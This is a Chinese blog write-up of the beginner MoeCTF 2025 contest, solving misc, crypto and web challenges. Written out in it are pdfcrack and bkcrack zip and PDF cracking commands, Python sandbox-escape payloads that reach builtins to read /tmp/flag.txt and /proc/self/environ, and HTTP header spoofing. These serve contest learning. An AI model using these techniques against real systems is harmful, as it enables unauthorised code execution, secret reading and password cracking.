---
title: 2025MoeCTF
author: Meiyouqian
blog_name: 玫幽倩的小博客
blog_url: https://mei-you-qian.github.io/
source_url: https://mei-you-qian.github.io/2025/10/28/2025MoeCTF
published_at: '2025-10-27'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- 电子取证
- Web安全
- Pwn
- Reverse
- Writeup
- Hexo
- Crypto
- Misc
- Mobile
- Web
- 新生赛
summary: 'Misc:::infoak后评价：这几天老是在玩做的比较慢，抽空做完了moectf的misc，总体评价是简单的没边了很适合新手（除了有一题我想的太复杂了自己在那边左脑打右脑，其实贼简单） 有不少音频题，这是别的misc几乎遇不到的
  好玩 ::: misc入门指北 一题给了pdf，说 果然很经典就是一个个打上去然后给它调...'
license: 版权归原作者所有
content_hash: sha256:7a6b711af74df78e49ca5db42f3cce1689f79dce33ad86592b352ec3bcfd369a
---

> **原文标题**：2025MoeCTF
> **作者 / 博客**：Meiyouqian（[玫幽倩的小博客](https://mei-you-qian.github.io/)）
> **原文链接**：<https://mei-you-qian.github.io/2025/10/28/2025MoeCTF>
> **发布日期**：2025-10-27 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# Misc

:::info
ak后评价：这几天老是在玩做的比较慢，抽空做完了moectf的misc，总体评价是简单的没边了很适合新手（除了有一题我想的太复杂了自己在那边左脑打右脑，其实贼简单）

有不少音频题，这是别的misc几乎遇不到的

好玩

:::

## misc入门指北

![](./images/01.webp)

一题给了pdf，说

![](./images/02.webp)

![](./images/03.webp)

果然很经典就是一个个打上去然后给它调成了白色的看不见而已，如果下边调黑其实也能出

![](./images/04.webp)

所以flag就是moectf{We1c0m3_7o_tH3_w0R1d_0f_m1sc3111aN3ous!!}

## ez_LSB

![](./images/05.webp)

很简单啊一看就是lsb隐写，那就放到stegslove里边看看就好了

![](./images/06.webp)

看见这样一串字bW9lY3Rme0xTQl8xc19zMF8xbnQ zcmVzdDFuZyEhc2o5d2R9

看起来就很像base64啊。毕竟48个字符数字也正好对应

![](./images/07.webp)

解得moectf{LSB_1s_s0_1nt3rest1ng!!sj9wd}

## SSTV

![](./images/08.webp)

结合提示，这个音频其实就是sstv的电码，听的我耳朵都要炸了

下个RXSSTV解码一下

由于SSTV工具是根据音频传递图片信息，正常解法需要一台设备播放一台设备收音，所以需要一个虚拟声卡，还能避免杂音的干扰。（我不明白为什么我用手机放它接收不到，但是我人声讲话可以）

![](./images/09.webp)

然后利用虚拟声卡我们就成功得到了flag

moectf{d3codiNG_SStV_reQu1REs-PATI3nC3}

## 捂住一只耳

![](./images/10.webp)

真的很喜欢muisc的misc

这个根据题目，应该是一个左右声道分离的事情

![](./images/11.webp)

很明显啊上边的有问题，先导出来看看

![](./images/12.webp)

听上去像摩斯电码

![](./images/13.webp)

找个现成的网站搞一下，flag出来了moectf{half_radio_in_xdu}

## Enchantment

![](./images/14.webp)

这题说是图片、附魔台听不懂，但给了一个流量包，打开来看看

![](./images/15.webp)

一看就这个最多，括号里还写个png，肯定和这个有关，先导出来看看

![](./images/16.png)

应该是png，把前后的多余东西删掉

![](./images/17.webp)

打开来还真是个附魔台，还是时运三，有点东西啊

所以附魔台上的文字就是这个文字咯？

注意到附魔台的文字其实是“标准银河字母”

![](./images/18.webp)

> ~~似乎没什么关系~~
>
> ![](./images/19.webp)
>
> ~~把png放到binwalk看一眼，发现有zlib~~
>
> ![](./images/20.webp)
>
> ~~这个是default compression，说明文件头是789C~~
>
> ![](./images/21.webp)
>
> ~~分离一下~~
>
> ![](./images/22.webp)
>
> ~~查看十六进制，发现这个.zlib文件没啥内容，而这个3E无后缀的文件虽然内容少但是似乎藏着些什么~~
>
> ![](./images/23.webp)
>
> ~~尝试解密看看能不能干个二维码出来~~

我真无语了就是直接对照着标准银河字母解密罢了

第一行：the_flag_is_below

第二行：now_you_have

第三行：mastered_enchanting

所以答案就是moectf{now_you_have_mastered_enchanting}。。。无语

## ez_png

![](./images/24.webp)

平平无奇吗，有点意思，看看照片

![](./images/25.webp)

这边说跟颜色无关，所以可以排除lsb隐写之类的了

骨骼，怀疑是藏东西了，binwalk一下

![](./images/26.webp)

看见有俩zlib

![](./images/27.webp)

提取出来先

3E直接空了，没用，删了

![](./images/28.webp)

？直接打开DB7C7的十六进制直接就出了？这也太简单了吧，这不binwalk使用题吗？？？

这题有上题一半恶心吗，我思考半天结果只是人力解密

flag：moectf{h1DdEn_P4YlOaD_IN-Id4T}

## Rush

新题来咯~

![](./images/29.webp)

这不就gif图片吗？直接stegSlove了

![](./images/30.png)

还是个残缺的

![](./images/31.png)

补一下就好了

moectf{QR_C0d3s_feATUR3_eRror_c0RRECt10N}

## ez_锟斤拷????

![](./images/32.webp)

这是连续的 UTF-8 容错字符以 GBK 解码的结果

![](./images/33.webp)

我们直接在乱码恢复网站搜索即可

![](./images/34.webp)

可以看到这边有

ｍｏｅｃｔｆ｛ＥｎＣ０ｄ１ｉｎｇ＿ｇｂＫ＿＠ｎＤ＿Ｕｔｆ＿８＿１ｓ＿４ｕｎ！！ｅｗｗｗｗ｝

moectf{EnC0d1ing_gbK_@nD_Utf_8_1s_4un!!ewwww}

## encrypted_pdf

![](./images/35.webp)

加密pdf

![](./images/36.png)

密码是简单的

那就尝试弱口令爆破呗

去kali用pdfcrack

说简单，那就先试试看数字呗

pdfcrack -f 1.pdf -n 1 -m 6 -c 0123456789qwertyuiopasdfghjklzxcvbnm

跑半天跑不出来

![](./images/37.webp)

老实了，直接去破解网站吧

![](./images/38.webp)

![](./images/39.webp)

有提示啊，直接搜吧

![](./images/40.webp)

![](./images/41.webp)

还有后半段，很神奇吧

moectf{Pdf_1s_r3a1ly_c0lor4ul_ihdw}

我去还不对吗

![](./images/42.webp)

矢量化一下吧

![](./images/43.webp)

moectf{Pdf_1s_r3a1ly_c0lor4ul!!ihdw}

这下对了

## ez_ssl

![](./images/44.webp)

![](./images/45.webp)

跟tls有关，先tcp搜一下log

![](./images/46.webp)

![](./images/47.webp)

上传的是ssl.log，不是这个

![](./images/48.webp)

好这个对了，就是这个

给他命名完.log后缀后放入tls

![](./images/49.webp)

![](./images/50.webp)

（上边是原来的）

![](./images/51.webp)

可以看到多了不少文件

![](./images/52.webp)

这zip都写脸上了，导出一下

![](./images/53.webp)

果然是个zip，打开来是flag.txt,说是密码是七位纯数字,那爆破起来很方便了(比隔壁lil简单多了)

![](./images/54.webp)

怎么突然报错了

![](./images/55.png)

噢要把这个冗余的删了才算

![](./images/56.webp)

然后去爆破就好了，很快的，16s

密码为：6921682

![](./images/57.webp)

怎么都喜欢塞Ook编码，跟隔壁磐石一模一样

![](./images/58.webp)

moectf{upI0@d-l0G_TO-DeCrYPT_uploAD}

## 万里挑一

![](./images/59.webp)

给了一大堆，但是密码我看了看就是数字和小写字母的集合

![](./images/60.webp)

20个字符

试试看爆破，好，大概要一年以上，明年见

好了肯定不是这样子做的，我们思考一下

首先尝试了伪加密，发现不是的

![](./images/61.webp)

其实我是想直接复制粘贴的，但显然随波逐流不太给力，直接死机了

![](./images/62.webp)

多重嵌套解压一下

![](./images/63.webp)

解压之后利用循环结构从G:\Misc\password\0\0\0\0中的pwd.txt文件遍历到G:\Misc\password\9\9\9\9的pwd.txt文件

再根据这些文件里的内容都是The password is:3ce3a183fdf9cb067c67的原理把冒号之后的3ce3a183fdf9cb067c67内容提取出来

![](./images/64.webp)

这密码字典不就来了，咱爆破去！

![](./images/65.webp)

欧克啊也是顺利爆出来了，a296a5ec1385f394e8cb是7571号文件

![](./images/66.webp)

额还有第二层？直接把明文写脸上了吗

但是我们找不到多余的信息了

根据明文的提示，我们不可能直接构造flag.txt，一定是通过明文.exe来搞出flag.txt的

这边我们新建文件，直接写4D5A90000300000004000000

直接拿这个最常见的Windows可执行文件12字节来创建个文件尝试明文爆破（主要还是利用了ZipCrypto很老的特点，直到一部分可以推出全部）

![](./images/67.webp)

去bkcrack.exe -C 1.zip -c “明文.exe” -p mingwen.bin

![](./images/68.webp)

解得如上，我们得到了key：eec878a3 6808e48f 3aa41bd8

bkcrack -C 1.zip -k eec878a3 6808e48f 3aa41bd8 -U new.zip easy

设置个新密码easy

![](./images/69.webp)

![](./images/70.webp)

easy作为密码直接打开就是了，然后就得解了（这个exe是没啥意义打不开的那种）

moectf{Y0u_h4v3_cho5en_7h3_r1ght_z1pf1le!!uysdgfsad}

## weird_photo

![](./images/71.webp)

小题，好玩

这种题感觉已经得心应手嗷，这不是注意CRC吗，一眼CRC有问题啊

![](./images/72.webp)

宽高有问题啊，改改就是了

![](./images/73.webp)

moectf{Image_Height_Restored}

## WebRepo

![](./images/74.webp)

想到了不好的回忆：指LilCTF

![](./images/75.webp)

![](./images/76.webp)

扫一下是这个内容，我们试着binwalk一下

![](./images/77.webp)

有个7zip

![](./images/78.webp)

定位后提取

![](./images/79.webp)

后缀一改，类似于是个git泄露的题目

![](./images/80.webp)

在这边我们可以看到在这个版本有flag的痕迹，我们利用指令git reset –hard 249ff41401736165cd4514cee7afcd31ecfe7d09回退到该版本

![](./images/81.webp)

![](./images/82.webp)

成功在同目录下还原flag

## Encrypted volume

![](./images/83.webp)

![](./images/84.webp)

压缩包打开就这俩，我研究了半辈子第一个文件到底藏啥了死活没研究出来

毕竟是0kb，我想半天想不明白能有啥，然后去爆破容器了，也不行

结果刚刚想到说可能是这个rar有问题

![](./images/85.webp)

果然，早该binwalk一下的，藏了个png

![](./images/86.png)

是个二维码，扫出来是这个:@(s<”A3F:89x541Ux[<

应该就是密码了，我们直接vc一下

![](./images/87.webp)

打开容器是个txt，是brainfuck编码

![](./images/88.webp)

其实蛮简单一题，就看能不能找到png了，找不到就做不出来，找到了就很顺（其实有点套娃的意思，最后的brainfuck没什么意义）

##

哈基米难没露躲

![](./images/89.webp)

是一个txt文件，打开来全是哈吉米

![](./images/90.webp)

我怀疑有哈吉米编码了

![](./images/91.webp)

主要是我之前刷到过这个视频（）

![](./images/92.webp)

搞半天不能用2.0的哈吉米翻译器，必须用1.0的简单base64加盐<https://lhlnb.top/hajimi/base64>

![](./images/93.webp)

搞半天还是假的！！！‌‌‌‌‍‬‍‌‌‌‌‍‬fakeflag‌‌‌‌‍‬‍‍‌‌‌‌‍‬‌‌‌‌‌‍‍‌‌‌‌‌‍‬‍‬{‌‌‌‌‍‬you‌‌‌‌‌‌‍‌‌‌‌‍‬‌‬‌‌‌‌‌‬‌‌‌‌‌‌‬‍‌‌‌‌‌‍‍‌‌‌‌‌‍‬‌‌‌‌‍‬‌‬‌‌‌‌‌‬‍‌‌‌‌‌‬‍‌‌‌‌‍‬‌‍‌‌‌‌‌‍‌_can_‌‌‌‌‌‌‬‌‌‌‌‌‌‌‌‌‌‌‬‍‌‌‌‌‌‍‌‌‌‌‌‌‌‍‌‌‌‌‌‌‌try‌‌‌‌‌‌‍‌‌‌‌‌‬‍‌‌‌‌‍‬‌‍‌‌‌‌‌‌‍_‌‌‌‌‍‬‌‬‌‌‌‌‍‬‍‌‌‌‌‌‌‬‍‌‌‌‌‌‍‬‌‌‌‌‌‍‍‌‌‌‌‍‬‌‬‌‌‌‌‍‬‍‍searching‌‌‌‌‌‌‌‌‌‌‌‌_text‌‌‌‌‌‍‬_‌‌‌‌‌‬‌‌‌‌‌‌‌‬‌‌‌‌‍‬‌‌‌‌‌‌‬‌‌‌‌‌‌‌‬‌‌‌‌‍‍Steganography}

叫我搜文本隐写，想不到什么文本隐写

我想复制这个text‌‌‌‌‌‍‬_‌‌‌‌‌‬‌‌‌‌‌‌‌‬‌‌‌‌‍‬‌‌‌‌‌‌‬‌‌‌‌‌‌‌‬‌‌‌‌‍‍Steganography去搜一下，结果中间爆出一堆问号

应该就是零宽了

![](./images/94.webp)

果然啊！！！moectf{1b8956b9-a423-4101-a1bd-65be33682c82}

![](./images/95.webp)

二血直接拿下！！！

## 2048_master

![](./images/96.webp)

这题做的很乱，我也是思路很乱

拿到一个exe游戏，直接玩我是没有那个心思

肯定是先想能不能ida一下

![](./images/97.webp)

![](./images/98.webp)

主要还是看见了字符串的内容，明白了flag藏在flag.txt中，但是不能提取出来，考虑到是2048，试试看能不能直接用CE修改数值

![](./images/99.webp)

![](./images/100.webp)

这边发现分数的确可以调，但是没法得到flag

因此转变思路变成了修改上部内容

而上边的内容不是直接用CE能解决的

![](./images/101.webp)

![](./images/102.webp)

这边发现生成了一个layout.dat会随时跟着exe更新

于是逆向思考能不能修改这个得到flag

![](./images/103.webp)

结合提示修改为2048，发现已经输出异常了

![](./images/104.webp)

此时随便按两下就有了

moectf{Y0u_4re_a_2048_m4st3r!!!!r0erowhu}

## 网谷杯-non-interlaced

Hint：神奇的图片有什么意义呢？

这边随手记录两道网谷杯的题目，两道misc，我也没参赛，别人给的，这边随便记一笔就是了

![](./images/105.webp)

这题打开发现长成这样子，按顺序一共九张奇怪的图片

按照正常的思路，应该是九张照片按什么顺序有一定做法

先看看1.png好了

![](./images/106.webp)

扔到随波逐流发现R这一条是有压缩包的样子

我们用stegslove打开，直接Red一行勾选完

![](./images/107.webp)

然后保存即可，同理看看9.png，发现这个是蓝色的一栏，且有着压缩包的文件尾

![](./images/108.webp)

然后就水到渠成了，全部按这个颜色顺序一个个来就是了。最后把十六进制拼起来

拼成了压缩包打开，是一个图片

![](./images/109.webp)

如图

## 网谷杯-Format-8bits

Hint：看不懂的汉字隐藏了什么秘密呢？

![](./images/110.webp)

直接binwalk，发现有个压缩包

![](./images/111.webp)

![](./images/112.webp)

是一堆乱码，其实一开始我是在想会不会是和422异或什么的，发现不是

结合之前做过的moe的题目

怀疑是乱码修复

问题是之前的网站不太行，这边新找了一个不错

<https://xth8013.com/tool/recoverCharset>

![](./images/113.webp)

得解

## MoeCTF指导版

史上最恶心人之题

![](./images/114.webp)

先照着按

![](./images/115.webp)

这边数数的时候不能再点投喂了

![](./images/116.webp)

24

![](./images/117.webp)

![](./images/118.webp)

主要是9.1

我写了半天才发现下边这个

![](./images/119.webp)

13930

所以是14101(有加分，要恶心死谁？)

![](./images/120.webp)

？？？

![](./images/121.webp)

重新搞了一次，73

所以账号是

241410173

![](./images/122.webp)

![](./images/123.webp)

![](./images/124.webp)

。我又被恶心了两遍，一个是压根没看前边有几个汉字，第二次是没想到是前三句，我还以为是前两个问题

![](./images/125.webp)

还有一句这个，所以第三块变成了14+28+14=56

241410156

![](./images/126.webp)

我们输入password

![](./images/127.webp)

改为incorrect!（我就知道又要搞我）

![](./images/128.webp)

![](./images/129.webp)

能看清的也是神人了

![](./images/130.webp)

找到之后直接看元素方便点

xbhiuebkjvs

![](./images/131.webp)

填入******

![](./images/132.webp)

![](./images/133.webp)

我们似乎必须先按一下翻转然后才能按出flag（或许是因为之前说flag被嵌在里边了吧）

![](./images/134.webp)

我再也不想做这题了

moectf{76498885-9445-3f2c-67e0-95ad523665c8}

## Pyjail 0

![](./images/135.webp)

![](./images/136.webp)

还要先搞ncat

![](./images/137.webp)

![](./images/138.webp)

搞了个中文版的

根据题目提示，先输入反着的内容，通过验证码

接下来输入文件地址，这边说和第十二章一样，那就应该是在环境变量里

直接输入/proc/self/environ看看

![](./images/139.webp)

直接就出了

## Pyjail 1

![](./images/140.webp)

在我做这个的时候正好看到了这个

![](./images/141.webp)

先不用，看看源码

![](./images/142.webp)

先看看python代码

其实我觉得有点像web题？

这边过滤了五个函数，我们的目标就是print出在/tmp目录下的flag文件

import杜绝了用别的方法打开，open也被过滤了，但我们必须打开才能看见flag

这边我们可以利用chr()一个个拼成最后的open，因此print中后半部分为[chr(111)+chr(112)+chr(101)+chr(110)]('/tmp/flag.txt').read()

但是光构造没用啊，必须要内置函数

为了逃逸python沙箱，我们需要利用getattr函数这个核心技巧，来安全访问内置函数

![](./images/143.webp)

为什么一定要构造的那么复杂？

![](./images/144.webp)

于是得到最后的payload：

print(getattr(**builtins**, ‘**dict**‘, **builtins**)[chr(111)+chr(112)+chr(101)+chr(110)]('/tmp/flag.txt').read())

具体步骤如图

![](./images/145.webp)

![](./images/146.webp)

得到flag

## Pyjail 2

![](./images/147.webp)

内容一致，就只是python程序不一样了（我说就很像web吧？）

![](./images/148.webp)

在刚刚的基础上又过滤了一大堆这种特殊字符，寻找方式绕过

由于下划线被禁，不能用刚刚的方法了

先搞明白刚刚的原理是什么

![](./images/149.webp)

主要是这样子六步

但由于被禁，我们无法获取__builtins__对象，也无法访问其__dict__属性，无法获取函数字典

这边考虑主要是这样子绕过

1，利用getattr与chr构造得到各个函数

比如我们这边可以用getattr(chr(95)+chr(95)+chr(103)+chr(101)+chr(116)+chr(105)+chr(116)+chr(101)+chr(109)+chr(95)+chr(95) )

来替换’**getitem**‘

2，利用global（）函数获取全局变量字典

利用这两步，分别以此构造出read函数，open函数等等即可得到最后的payload

![](./images/150.webp)

这边分为了八步：

1，global函数获取全局变量字典

2，获取字典的 `__getitem__`方法，使用 `getattr`获取 `__getitem__`方法，也就相当于了[]操作符

![](./images/151.webp)

3，利用步骤二的getitem方法获取 `__builtins__`对象

![](./images/152.webp)

4，有了 `__builtins__`对象，即可访问获取`open`函数

![](./images/153.webp)

5，调用open函数打开文件

6，获取read

![](./images/154.webp)

7，用read打开文件

8，打印即可

print(getattr(getattr(getattr(globals(), chr(95)+chr(95)+chr(103)+chr(101)+chr(116)+chr(105)+chr(116)+chr(101)+chr(109)+chr(95)+chr(95))(chr(95)+chr(95)+chr(98)+chr(117)+chr(105)+chr(108)+chr(116)+chr(105)+chr(110)+chr(115)+chr(95)+chr(95)), chr(111)+chr(112)+chr(101)+chr(110))(chr(47)+chr(116)+chr(109)+chr(112)+chr(47)+chr(102)+chr(108)+chr(97)+chr(103)+chr(46)+chr(116)+chr(120)+chr(116)), chr(114)+chr(101)+chr(97)+chr(100))())

![](./images/155.webp)

得到flag

## Pyjail 3

![](./images/156.webp)

![](./images/157.webp)

这边可以看见直接把__builtins__改成None了，也就是说我们无法调用所有的内置函数

后边的{}也说了我们没有任何的预定义的局部变量

面对这种情况，或许只能利用__import__导入模块了

不知道__import__(‘os’).system(‘’)行不行

![](./images/158.webp)

可以先试试看，至少简单表达式是可以的

getattr(getattr(().**class**.**base**.**subclasses**()[132].**init**.**globals**[‘sys’],’modules’)[‘os’],’read’)(getattr(getattr(().**class**.**base**.**subclasses**()[132].**init**.**globals**[‘sys’],’modules’)[‘os’],’open’)(‘/tmp/flag.txt’), 1000)

# Crypto

## Crypto入门指北

![](./images/159.webp)

这个入门指北主要讲的就是EIGamal的密码了，是继RSA以来另一个有意思的密码，我觉得值得深挖

![](./images/160.webp)

所以这题把私钥给泄露了，肯定是能做出来的

![](./images/161.webp)

利用这个公式就能解出题目的答案

我们直接先求s = pow(c1, x, p)

然后求s的模逆元s_inv = pow(s, -1, p)

最后直接求m = (c2 * s_inv) % p

然后再long_to_bytes即可

![](./images/162.webp)

moectf{th1s_1s_y0ur_f1rst_ElG@m@l}

## ez_DES

![](./images/163.webp)

分组密码吗？有点意思

先看看什么是DES

![](./images/164.webp)

![](./images/165.webp)

我们一步步倒着看

![](./images/166.webp)

这边知道了c，也知道了这个encrypt函数是啥意思，目前下边的c是key加密的flag内容

而key如下，是五个固定＋三个随机

![](./images/167.webp)

那我们直接写代码逆向回去就好了

注意这边key需要遍历一下

![](./images/168.webp)

得到答案

Found flag: moectf{_Ju5t envmEra+e.!}

Key: ezdes8br

## baby_next

![](./images/169.webp)

![](./images/170.webp)

看起来就是rsa的题目呀

前边告诉我们flag一共38位，有八位是moectf{}

![](./images/171.webp)

题目说很好分解，那我们直接上yafu

果然很好分解

p = 9835790642950870702456388102541833011851580184211232019829465812360043670916676289614924432072209183922656300400121695605187082642402117584019839337925591

q = 9835790642950870702456388102541833011851580184211232019829465812360043670916676289614924432072209183922656300400121695605187082642402117584019839297179867

直接输入rsa（也只会写这个代码了

![](./images/172.webp)

![](./images/173.png)

还是rsa简单

moectf{vv0W_p_m1nu5_q_i5_r34l1y_sm4lI}

## ez_square

![](./images/174.webp)

欸又是rsa的题，还是这个熟练点

![](./images/175.webp)

这题主要是n不好分解，所以给了个hint来辅助一下，辅助我们得到p和q

一边是（p+q）^2mod(p*q)=hint的式子，一边是p*q=n的式子，两个等式求p和q两个未知量，正好求解

结合题目，这边hint计算后为平方数

是 2343458209274425996985047093820966198128351630302072151512123489799998738482601894111632387083653590921895308705989628111300210058143690024967352474744452 的平方

![](./images/176.webp)

代码必须合适才能解出来，不然等半天也搞不出来

p = 8063541879684999172434156846785579383392012202377476576385935453837904086104134169422578105606735811577484535836740321806192056243591239447944792906642589

q = 10407000088959425169419203940606545581520363832679548727898058943637902824586736063534210492690389402499379844542729949917492266301734929472912145381387041

![](./images/177.webp)

然后还是经典rsa代码

![](./images/178.png)

## ezBSGS

![](./images/179.webp)

要求满足13^x=114514mod100000000000099的最小整数x

专门提一嘴题目，那肯定是和BSGS拖不了干系了

![](./images/180.webp)

与题干几乎一致，我们也能满足114514和100000000000099互质

![](./images/181.webp)

直接修改已有脚本

![](./images/182.webp)

依次输入100000000000099，13，114514，

![](./images/183.webp)

得到flag

moectf{18272162371285}

## ezAES

![](./images/184.webp)

![](./images/185.webp)

从后往前看，enc=aes（key，flag），enc已知，key已知，aes算法已知，求flag

![](./images/186.webp)

代码写的比较烦，有10 轮完整操作（SubBytes、ShiftRows、MixColumns、AddRoundKey） + 1 轮最终轮

总的来说就是有逆字节替换、逆行移位、逆列混合等操作

## happyRSA

![](./images/187.webp)

这个太眼熟了，nss也有一题happyRSA

![](./images/188.webp)

上边的是本题，下边的是nss的

![](./images/189.webp)

要我说其实差不多对吗，都是多给了一个方程求p和q

x=power_tower_mod(n_phi + 1, r, pow(n_phi, 3))

求出p和q这题就结束了

![](./images/190.webp)

power_tower_mod函数如上，迭代这个123456次

x=power_tower_mod(p+q, r, (p+q)**3)

## ezlegendre

![](./images/191.webp)

给了一堆三十九位的数字串

![](./images/192.webp)

## 杂交随机数

![](./images/193.webp)

![](./images/194.webp)

代码如上，在尝试了几次之后可以发现其实压根就不随机，最后的输出数和flag息息相关，并且唯一，因此我们可以就这个输出数直接给逆推回flag（甚至还可以爆破？但是或许太麻烦了）

我们逐块分析

![](./images/195.webp)

lfsr函数，两个参数，先把mask填充的和这个data一样长，然后把这俩玩意异或了，然后再算算这个异或出来的东西的1的个数是奇数还是偶数，奇数就1，偶数就0，把data左移一位来放上这个0/1

![](./images/196.webp)

接下来是四个参数的lcg函数，生成的是伪随机序列，就是进行了个计算而已，没什么好说的

![](./images/197.webp)

后边先初始化，x转化为64位二进制字符，然后分成两半，前一半给L，后一半给R，b是个固定的值，m也是，这俩都是后期给lcg玩的应该

![](./images/198.webp)

核心是这个循环，显然循环了整整2025次，先管R叫mask，然后seed是当前的L的二进制整数，再用lfsr函数把L和R结合自更新出新的L

然后再用lcg函数生成新的R（参数为现在的R，-233，seed,2^32）

最后交换L和R的位置

就这种事情还干了2025次

![](./images/199.webp)

最后拼起来再转整数

最后得到了我们这个整数，所以我们要转回去的话，先把现在这个搞成二进制的，拆开来

然后进2025次循环，每次循环就先置换，置换完了还原R，然后还原L，这个地方有点难度因为他本来就是自加密

![](./images/200.webp)

搜索一下其实可以搜到这个算法

## happyrsa

![](./images/201.webp)

是一道RSA的题目

![](./images/202.webp)

这边主要是多了一个函数，递归123456次，然后a是一直不变的

m不断变为小于或等于该整数m的相对素数的数量

最后返回a的a%m次方再取m的余

a其实是不变的，k也知道了就是取123456次递归，问题只在于m的变化，即m在123456次后会变成什么样子

理清了加密思路后我们看看这边怎么做

首先是提示，↑↑表示幂塔（tetration）运算

![](./images/203.webp)

幂塔，顾名思义就是个塔（）

因为有提示，所以我们直接可以得到下边的这个式子

![](./images/204.webp)

这边还是主要由于这个简化形式，否则怕是难做

于是解密步骤化为了下述的三部

![](./images/205.webp)

化简出来后，我们就可以用x表示N，即n_phi了，那样的话N其实已知了

然后恢复p和q，毕竟p+q已知，pq已知

接着最后解密m即可，就没难度了

这边最难的部分还是化简，还要再深思一下，我实在不明白怎么化简的

![](./images/206.webp)

主要还是这样子三步，化简出来就简单了

得到flag：moectf{rsa_and_s7h_e1se}

## 神秘数字太多了

![](./images/207.webp)

和BSGS算法息息相关

我们需要构造这个N个1

![](./images/208.webp)

直接这样子即可，所以我们要找的N其实就是上述式子的k

于是式子转变为了

![](./images/209.webp)

![](./images/210.webp)

直接用BSGS算法

![](./images/211.webp)

输入即可得到答案

moectf{7718260004383}

# Web

:::info
ak啦！真的超有意思，非常适合新手，特别好玩，也很生动，虽然可能有点太简单了（）

:::

## 0 Web入门指北

![](./images/212.webp)

给了个指北说明书，跟题目我看没什么关系

![](./images/213.webp)

还给了七个上锁的zip，有点意思

所以第一题应该只和txt文件有关了

![](./images/214.webp)

给了一大长串的JSfuck编码

可以直接按F12进入控制台，然后输入这个jsfuck代码运行，看见答案

![](./images/215.webp)

moectf{jv@vScr1p7_14_so0o0o0o_inT3r3&t!!!}

## Moe笑传之猜猜爆

![](./images/216.webp)

点开来查看源码

![](./images/217.webp)

这题是在和randomNumber比较

所以我们可以直接打开控制台，输入randomNumber，然后把这个数字拿去猜，百猜百中

![](./images/218.webp)

得到答案FLAG: moectf{d5819f8f-6c5f-e4a2-7131-67cece980472}

## 01 第一章 神秘的手镯

![](./images/219.webp)

这个题还是反向代理的，还得下个websocket的软件

![](./images/220.webp)

打开来我们玄天至宝

![](./images/221.webp)

至于迷咒，我看就是txt里边的内容吧

![](./images/222.webp)

哦这边主要是考无法粘贴怎么输入进去

直接F12，然后在元素区定位这个框

![](./images/223.webp)

然后把这行字“在此输入万言启封咒”改成密文

![](./images/224.webp)

然后就出答案了

moectf{f_i2_1s_Your_g00d_fri3nd!!}

![](./images/225.webp)

也是有小说密码了

@Dxyoyugnd8EHrg7NaXaSA1J

## 02 第二章 初识金曦玄轨

![](./images/226.webp)

一道考Http请求包的题目哇，先连接看看

![](./images/227.webp)

按下ctrl+u即可用神识探查其中文字

![](./images/228.webp)

让我们前往黄金轨道看看

![](./images/229.webp)

什么？！天道。。拒绝了我。。。。

![](./images/230.webp)

还是要学一下这个http包怎么写吧

不过这题其实直接抓包然后看这个网站就行了

![](./images/231.webp)

确实在破阵盘这不直接看见了（所以抓包软件就是破阵盘？？？）

moectf{0bs3rv3_Th3_Gold3n_traiL}

![](./images/232.webp)

来了这不就fAMwxQ2rEhbXWUw9IJmvU4ec

![](./images/233.webp)

看这玩意中二的

## 03 第三章 问剑石！篡天改命！

![](./images/234.webp)

![](./images/235.webp)

改东西呗

![](./images/236.webp)

直接抓包然后篡改天道，资质直接S，光芒也给直接干到flowing_azure_clouds

然后发送请求就能看见flag

moectf{gEt-pO5T-TraNSMIssion_15-4_gOoD_mEthoD!!110}

![](./images/237.webp)

小说解压密码：cBrtGRQSKeLvty0@lKyFpU@Z

是很经典的打脸环节（虽然资质是假的）

## 04 第四章 金曦破禁与七绝傀儡阵

（我其实很好奇为什么要把04设置的比05难导致04出现在05后边了）

![](./images/238.webp)

![](./images/239.webp)

确实是真经

### 磐石傀儡

![](./images/240.webp)

这真是教程题啊，太适合新生了，比如我

![](./images/241.webp)

![](./images/242.webp)

我们直接给url添加参数即可

![](./images/243.webp)

获得玉简碎片: bW9lY3Rme0Mw不知道后边会不会有用

> 做完之后的答案如下：
>
> ![](./images/244.webp)

好第二关

### 织云傀儡

![](./images/245.webp)

post请求

![](./images/246.webp)

![](./images/247.webp)

直接hackbar插件载入即可

获得玉简碎片: bjZyNDd1MTQ3

> 做完之后的答案如下：
>
> ![](./images/248.webp)

好第三关

### 溯源傀儡

![](./images/249.webp)

第三关要本地访问

利用X-Forwarded-For连到自己这边

![](./images/250.webp)

![](./images/251.webp)

加上就能看见回显答案了

![](./images/252.webp)

获得玉简碎片: MTBuNV95MHVy

> 做完之后的答案如下：
>
> ![](./images/253.webp)

输入soul什么的进入第四关

### 器灵傀儡

![](./images/254.webp)

使用moe browser，去哪搞这个，直接修改浏览器标识即可

user-agent改成这个就行

![](./images/255.webp)

看见答案了

![](./images/256.webp)

获得玉简碎片: X2g3N1BfbDN2

> 做完之后的答案如下：
>
> ![](./images/257.webp)

/heart_seal进入第五关

### 心印傀儡

![](./images/258.webp)

修改身份认证来了

![](./images/259.webp)

这边记一下这些sec-fetch

![](./images/260.webp)

![](./images/261.webp)

![](./images/262.webp)

![](./images/263.webp)

当然这题跟这些都没关系，这题考cookie来的

![](./images/264.webp)

直接加入这个cookie就好了

![](./images/265.webp)

获得玉简碎片: M2xfMTVfcjM0

> 做完之后的答案如下：
>
> ![](./images/266.webp)
>
> ![](./images/267.webp)

/pathfinder前往第六关！！！

### 前尘傀儡

![](./images/268.webp)

考的referer

![](./images/269.webp)

![](./images/270.webp)

所以我们加入Referer:[http://panshi/entry即可](http://panshi/entry%E5%8D%B3%E5%8F%AF)

![](./images/271.webp)

获得玉简碎片: bGx5X2gxOWgh

> 做完之后的答案如下：
>
> ![](./images/272.webp)

/void_rebirth最后一关去咯

### 逆转傀儡

![](./images/273.webp)

这啥玩意，春秋蛊吗

> 这边学到个扫描的方法，记一下
>
> ![](./images/274.webp)

![](./images/275.webp)

就直接put新生！就好啦？

![](./images/276.webp)

获得玉简碎片: fQ==，这不是一眼base64吗

> 做完之后的答案如下：
>
> ![](./images/277.webp)
>
> ![](./images/278.webp)

/final_success走我们去合成玄机秘钥

![](./images/279.webp)

应该就是base64了，我们集合一下通关玉简bW9lY3Rme0MwbjZyNDd1MTQ3MTBuNV95MHVyX2g3N1BfbDN2M2xfMTVfcjM0bGx5X2gxOWghfQ==

![](./images/280.webp)

得到答案moectf{C0n6r47u14710n5_y0ur_h77P_l3v3l_15_r34lly_h19h!}

